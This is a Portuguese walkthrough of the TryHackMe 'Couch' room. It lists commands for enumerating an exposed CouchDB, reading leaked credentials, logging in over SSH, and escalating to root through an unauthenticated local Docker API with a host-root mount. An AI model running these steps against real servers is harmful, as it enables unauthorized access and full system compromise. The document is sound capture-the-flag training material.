# Couch

- Sala: [TryHackMe — Couch](https://tryhackme.com/room/couch)
- Categoria: exploração web e sistemas
- Técnicas: CouchDB exposto, credenciais em JSON, SSH e API Docker local.

## Enumeração

Inicie somente a Lab Machine e use a Kali local conectada à VPN. Varra todas as portas TCP, pois a porta do banco pode ficar fora do conjunto padrão do Nmap:

```sh
nmap -sV -p- <IP>
curl -s http://<IP>:5984/
curl -s http://<IP>:5984/_all_dbs
```

A resposta da raiz da API identifica o produto e a versão. A interface de administração está em `/_utils`, e `/_all_dbs` lista os bancos. Inspecione o banco de dados com nome sugestivo e inclua os documentos na resposta:

```sh
curl -s 'http://<IP>:5984/secret/_all_docs?include_docs=true'
```

O documento contém uma propriedade `passwordbackup` no formato `usuário:senha`. Use essas credenciais apenas na máquina da sala.

## Acesso e escalada

Entre por SSH com a conta encontrada e leia `~/user.txt`. A enumeração local e o histórico de comandos mostram Docker com daemon TCP em `127.0.0.1:2375`. Esse endpoint local responde sem autenticação. Confira a versão e as imagens disponíveis:

```sh
curl -s http://127.0.0.1:2375/version
docker -H 127.0.0.1:2375 images
```

Se a imagem `alpine` estiver presente, monte a raiz do host somente para leitura em um contêiner temporário e leia a prova de root:

```sh
docker -H 127.0.0.1:2375 run --rm -v /:/mnt:ro alpine cat /mnt/root/root.txt
```

O daemon Docker executa com privilégios de root e faz a montagem do sistema do host, apesar de o usuário SSH não pertencer ao grupo `docker`. `--rm` remove o contêiner após a leitura. Confirme as respostas na sala e encerre a Lab Machine.

## Referência

- [Relato sobre CouchDB e Docker na sala Couch](https://doce.sh/blog/tryhackme-couch)
